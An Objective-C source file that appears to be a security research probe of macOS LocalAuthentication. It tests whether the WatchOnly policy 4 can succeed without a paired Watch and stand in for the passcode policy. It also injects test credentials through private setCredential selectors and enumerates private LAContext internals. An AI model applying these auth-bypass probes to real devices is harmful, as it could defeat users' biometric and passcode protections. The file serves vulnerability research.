/*
 * lacontext_policy4_probe.m — LAContext Policy 4 (WatchOnly) Auth Bypass Probe
 *
 * Phase 23.2: Investigates why evaluatePolicy:4 returns YES without a paired Watch.
 * Tests if Policy 4 success can substitute for Policy 2 in auth flows.
 * Tests credential injection via setCredential:type:.
 *
 * Build: clang -o lacontext_policy4_probe lacontext_policy4_probe.m -framework Foundation -framework LocalAuthentication -lobjc -fobjc-arc -arch arm64
 */

#import <Foundation/Foundation.h>
#import <LocalAuthentication/LocalAuthentication.h>
#include <objc/runtime.h>
#include <stdio.h>
#include <dlfcn.h>

/* Policy constants — use raw integers since LAPolicy is already defined */
#define kLAPolicyBiometricOnly 1
#define kLAPolicyBiometricOrPasscode 2
#define kLAPolicyBiometricOrWatch 3
#define kLAPolicyWatchOnly 4
#define kLAPolicyWristDetection 5
#define kLAPolicyCompanionApproval 6

/* ---- Test 1: canEvaluatePolicy for all policies ---- */
static void testCanEvaluate(void) {
    printf("=== Test 1: canEvaluatePolicy for all policies ===\n");

    for (int policy = 1; policy <= 10; policy++) {
        LAContext *ctx = [[LAContext alloc] init];
        NSError *error = nil;
        @try {
            BOOL can = [ctx canEvaluatePolicy:(LAPolicy)policy error:&error];
            printf("  Policy %d: %s", policy, can ? "YES" : "NO");
            if (error) {
                printf(" (err: %ld %s)", (long)error.code, [[error localizedDescription] UTF8String]);
            }
            printf("\n");
        } @catch (NSException *e) {
            printf("  Policy %d: EXCEPTION %s\n", policy, [[e reason] UTF8String]);
        }
    }
}

/* ---- Test 2: evaluatePolicy 4 (WatchOnly) ---- */
static void testEvaluatePolicy4(void) {
    printf("\n=== Test 2: evaluatePolicy:4 (DeviceOwnerAuthenticationWithWatch) ===\n");

    LAContext *ctx = [[LAContext alloc] init];

    /* Check canEvaluate first */
    NSError *canError = nil;
    BOOL canEval = [ctx canEvaluatePolicy:kLAPolicyWatchOnly error:&canError];
    printf("  canEvaluatePolicy:4 = %s\n", canEval ? "YES" : "NO");
    if (canError) {
        printf("  canEvaluate error: %s (code: %ld)\n",
               [[canError localizedDescription] UTF8String], (long)canError.code);
    }

    /* Check biometryType */
    if ([ctx respondsToSelector:@selector(biometryType)]) {
        printf("  biometryType: %ld\n", (long)ctx.biometryType);
    }

    /* Check evaluatedPolicyDomainState */
    if ([ctx respondsToSelector:@selector(evaluatedPolicyDomainState)]) {
        NSData *state = ctx.evaluatedPolicyDomainState;
        printf("  evaluatedPolicyDomainState: %s (%lu bytes)\n",
               state ? "present" : "nil", (unsigned long)state.length);
    }

    /* Try non-interactive first */
    ctx.interactionNotAllowed = YES;
    printf("  interactionNotAllowed = YES\n");
    printf("  Calling evaluatePolicy:4...\n");
    __block BOOL completed = NO;
    __block BOOL succeeded = NO;
    __block NSError *evalError = nil;

    [ctx evaluatePolicy:kLAPolicyWatchOnly
        localizedReason:@"Research probe"
                  reply:^(BOOL success, NSError *error) {
        succeeded = success;
        evalError = error;
        completed = YES;
        printf("  evaluatePolicy:4 callback: success=%s\n", success ? "YES" : "NO");
        if (error) {
            printf("  error: %s (code: %ld, domain: %s)\n",
                   [[error localizedDescription] UTF8String],
                   (long)error.code,
                   [[error domain] UTF8String]);
        }
    }];

    /* Wait for async callback */
    NSDate *timeout = [NSDate dateWithTimeIntervalSinceNow:5.0];
    while (!completed && [[NSDate date] compare:timeout] == NSOrderedAscending) {
        [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
    }

    if (!completed) printf("  TIMEOUT — no callback within 5s\n");
}

/* ---- Test 3: Compare Policy 4 vs Policy 2 ---- */
static void testPolicyComparison(void) {
    printf("\n=== Test 3: Policy Comparison (can Policy 4 substitute for Policy 2?) ===\n");

    struct {
        LAPolicy policy;
        const char *name;
    } policies[] = {
        {kLAPolicyBiometricOnly, "BiometricOnly (1)"},
        {kLAPolicyBiometricOrPasscode, "BiometricOrPasscode (2)"},
        {kLAPolicyBiometricOrWatch, "BiometricOrWatch (3)"},
        {kLAPolicyWatchOnly, "WatchOnly (4)"},
        {kLAPolicyWristDetection, "WristDetection (5)"},
        {kLAPolicyCompanionApproval, "CompanionApproval (6)"},
    };

    for (int i = 0; i < 6; i++) {
        LAContext *ctx = [[LAContext alloc] init];
        NSError *error = nil;
        @try {
            BOOL can = [ctx canEvaluatePolicy:policies[i].policy error:&error];
            printf("  %-30s canEvaluate=%s", policies[i].name, can ? "YES" : "NO");
            if (error) printf(" code=%ld", (long)error.code);
            printf("\n");
        } @catch (NSException *e) {
            printf("  %-30s EXCEPTION\n", policies[i].name);
        }
    }
}

/* ---- Test 4: setCredential influence on policy evaluation ---- */
static void testCredentialInjection(void) {
    printf("\n=== Test 4: Credential Injection & Policy Influence ===\n");

    /* From Phase 17.1: setCredential:type:0 accepts data from unprivileged */

    /* Test: set credential then evaluate policy */
    /* Use the 4-arg variant setCredential:type:options:error: */
    SEL setCredSel4 = NSSelectorFromString(@"setCredential:type:options:error:");

    for (int credType = -1; credType <= 3; credType++) {
        LAContext *ctx = [[LAContext alloc] init];
        NSData *cred = [@"test_credential" dataUsingEncoding:NSUTF8StringEncoding];

        @try {
            BOOL result = NO;
            if ([ctx respondsToSelector:setCredSel4]) {
                NSMethodSignature *sig = [ctx methodSignatureForSelector:setCredSel4];
                NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
                [inv setTarget:ctx];
                [inv setSelector:setCredSel4];
                [inv setArgument:&cred atIndex:2];
                NSInteger ct = credType;
                [inv setArgument:&ct atIndex:3];
                NSDictionary *opts = @{};
                [inv setArgument:&opts atIndex:4];
                NSError *credError = nil;
                [inv setArgument:&credError atIndex:5];
                [inv invoke];
                [inv getReturnValue:&result];
            } else {
                SEL setCredSel = NSSelectorFromString(@"setCredential:type:");
                NSMethodSignature *sig = [ctx methodSignatureForSelector:setCredSel];
                NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
                [inv setTarget:ctx];
                [inv setSelector:setCredSel];
                [inv setArgument:&cred atIndex:2];
                NSInteger ct = credType;
                [inv setArgument:&ct atIndex:3];
                [inv invoke];
                [inv getReturnValue:&result];
            }

            /* Now check if policy 4 evaluation changes */
            NSError *error = nil;
            BOOL canEval = [ctx canEvaluatePolicy:kLAPolicyWatchOnly error:&error];

            printf("  credType=%2d setResult=%s → canEvaluate:4=%s",
                   credType, result ? "YES" : "NO", canEval ? "YES" : "NO");
            if (error) printf(" err=%ld", (long)error.code);
            printf("\n");

            /* Also test policy 2 */
            error = nil;
            BOOL canEval2 = [ctx canEvaluatePolicy:kLAPolicyBiometricOrPasscode error:&error];
            printf("               canEvaluate:2=%s", canEval2 ? "YES" : "NO");
            if (error) printf(" err=%ld", (long)error.code);
            printf("\n");
        } @catch (NSException *e) {
            printf("  credType=%2d EXCEPTION: %s\n", credType, [[e reason] UTF8String]);
        }
    }
}

/* ---- Test 5: LAContext private properties ---- */
static void testPrivateProperties(void) {
    printf("\n=== Test 5: LAContext Private Properties ===\n");

    LAContext *ctx = [[LAContext alloc] init];

    /* Interesting private properties */
    const char *props[] = {
        "isCredentialSet",
        "credentialType",
        "evaluationReason",
        "canEvaluateMechanisms",
        "allowedMechanisms",
        "effectiveMechanisms",
        "interactionNotAllowed",
        "isUIRequired",
        "biometricType",
        "domainState",
        "isPasscodeSet",
        "supportedEventTypes",
        NULL
    };

    for (int i = 0; props[i]; i++) {
        SEL sel = NSSelectorFromString([NSString stringWithUTF8String:props[i]]);
        if ([ctx respondsToSelector:sel]) {
            @try {
                #pragma clang diagnostic push
                #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
                id result = [ctx performSelector:sel];
                #pragma clang diagnostic pop
                printf("  %s: %s\n", props[i],
                       result ? [[result description] UTF8String] : "(nil)");
            } @catch (NSException *e) {
                printf("  %s: EXCEPTION %s\n", props[i], [[e reason] UTF8String]);
            }
        }
    }

    /* Check LADomainStateCompanion */
    printf("\n  --- LADomainStateCompanion ---\n");
    Class companionClass = NSClassFromString(@"LADomainStateCompanion");
    if (companionClass) {
        unsigned int count = 0;
        Method *methods = class_copyMethodList(companionClass, &count);
        printf("  Methods (%u):\n", count);
        for (unsigned int i = 0; i < count; i++) {
            printf("    %s\n",
                   [NSStringFromSelector(method_getName(methods[i])) UTF8String]);
        }
        free(methods);

        @try {
            id companion = [[companionClass alloc] init];
            if (companion) {
                printf("  Instantiated: %s\n", [[companion description] UTF8String]);

                /* Check stateHashForCompanionType: */
                SEL hashSel = NSSelectorFromString(@"stateHashForCompanionType:");
                if ([companion respondsToSelector:hashSel]) {
                    for (int type = 0; type <= 5; type++) {
                        NSMethodSignature *sig = [companion methodSignatureForSelector:hashSel];
                        NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
                        [inv setTarget:companion];
                        [inv setSelector:hashSel];
                        [inv setArgument:&type atIndex:2];
                        [inv invoke];
                        __unsafe_unretained id hash = nil;
                        [inv getReturnValue:&hash];
                        printf("    companionType=%d hash=%s\n", type,
                               hash ? [[hash description] UTF8String] : "(nil)");
                    }
                }
            }
        } @catch (NSException *e) {
            printf("  threw: %s\n", [[e reason] UTF8String]);
        }
    }
}

/* ---- Test 6: Evaluate Policy 4 with credential set ---- */
static void testPolicy4WithCredential(void) {
    printf("\n=== Test 6: Evaluate Policy 4 After setCredential ===\n");

    LAContext *ctx = [[LAContext alloc] init];

    /* Set type 0 credential */
    NSData *cred = [@"bypass_test" dataUsingEncoding:NSUTF8StringEncoding];
    SEL setCredSel = NSSelectorFromString(@"setCredential:type:");
    if (![ctx respondsToSelector:setCredSel]) {
        printf("  [-] setCredential:type: not available\n");
        return;
    }

    NSMethodSignature *sig = [ctx methodSignatureForSelector:setCredSel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:ctx];
    [inv setSelector:setCredSel];
    [inv setArgument:&cred atIndex:2];
    int credType = 0;
    [inv setArgument:&credType atIndex:3];
    [inv invoke];
    BOOL setResult = NO;
    [inv getReturnValue:&setResult];
    printf("  setCredential(type=0): %s\n", setResult ? "YES" : "NO");

    /* interactionNotAllowed = YES → force non-interactive eval */
    ctx.interactionNotAllowed = YES;
    printf("  interactionNotAllowed = YES\n");

    /* Evaluate Policy 4 */
    __block BOOL completed = NO;
    [ctx evaluatePolicy:kLAPolicyWatchOnly
        localizedReason:@"Research probe"
                  reply:^(BOOL success, NSError *error) {
        completed = YES;
        printf("  evaluatePolicy:4 → success=%s\n", success ? "YES" : "NO");
        if (error) {
            printf("  error: code=%ld domain=%s desc=%s\n",
                   (long)error.code, [[error domain] UTF8String],
                   [[error localizedDescription] UTF8String]);
        }
    }];

    NSDate *timeout = [NSDate dateWithTimeIntervalSinceNow:5.0];
    while (!completed && [[NSDate date] compare:timeout] == NSOrderedAscending) {
        [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
    }
    if (!completed) printf("  TIMEOUT\n");

    /* Also try Policy 2 with same credential */
    LAContext *ctx2 = [[LAContext alloc] init];
    sig = [ctx2 methodSignatureForSelector:setCredSel];
    inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:ctx2];
    [inv setSelector:setCredSel];
    [inv setArgument:&cred atIndex:2];
    [inv setArgument:&credType atIndex:3];
    [inv invoke];
    ctx2.interactionNotAllowed = YES;

    completed = NO;
    [ctx2 evaluatePolicy:kLAPolicyBiometricOrPasscode
         localizedReason:@"Research probe"
                   reply:^(BOOL success, NSError *error) {
        completed = YES;
        printf("  evaluatePolicy:2 → success=%s\n", success ? "YES" : "NO");
        if (error) {
            printf("  error: code=%ld domain=%s\n",
                   (long)error.code, [[error domain] UTF8String]);
        }
    }];

    timeout = [NSDate dateWithTimeIntervalSinceNow:5.0];
    while (!completed && [[NSDate date] compare:timeout] == NSOrderedAscending) {
        [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
    }
    if (!completed) printf("  TIMEOUT\n");
}

/* ---- Test 7: LAContext mechanism analysis ---- */
static void testMechanisms(void) {
    printf("\n=== Test 7: LAContext Mechanism Analysis ===\n");

    LAContext *ctx = [[LAContext alloc] init];

    /* Check which mechanisms are involved in Policy 4 */
    SEL mechSel = NSSelectorFromString(@"_mechanismsForPolicy:error:");
    if ([ctx respondsToSelector:mechSel]) {
        for (int policy = 1; policy <= 6; policy++) {
            NSMethodSignature *sig = [ctx methodSignatureForSelector:mechSel];
            NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
            [inv setTarget:ctx];
            [inv setSelector:mechSel];
            [inv setArgument:&policy atIndex:2];
            NSError *error = nil;
            [inv setArgument:&error atIndex:3];
            @try {
                [inv invoke];
                __unsafe_unretained id mechs = nil;
                [inv getReturnValue:&mechs];
                printf("  Policy %d mechanisms: %s\n", policy,
                       mechs ? [[mechs description] UTF8String] : "(nil)");
            } @catch (NSException *e) {
                printf("  Policy %d: EXCEPTION %s\n", policy, [[e reason] UTF8String]);
            }
        }
    } else {
        printf("  _mechanismsForPolicy:error: NOT available\n");
    }

    /* Check LARight */
    printf("\n  --- LARight ---\n");
    Class rightClass = NSClassFromString(@"LARight");
    if (rightClass) {
        unsigned int count = 0;
        Method *methods = class_copyMethodList(rightClass, &count);
        for (unsigned int i = 0; i < count && i < 20; i++) {
            printf("    %s\n",
                   [NSStringFromSelector(method_getName(methods[i])) UTF8String]);
        }
        if (count > 20) printf("    ... +%u more\n", count - 20);
        free(methods);
    }
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("LAContext Policy 4 WatchOnly Auth Bypass Probe — Phase 23.2\n");
        printf("PID: %d  UID: %d\n\n", getpid(), getuid());

        testCanEvaluate();
        testEvaluatePolicy4();
        testPolicyComparison();
        testCredentialInjection();
        testPrivateProperties();
        testPolicy4WithCredential();
        testMechanisms();

        printf("\n=== Complete ===\n");
    }
    return 0;
}
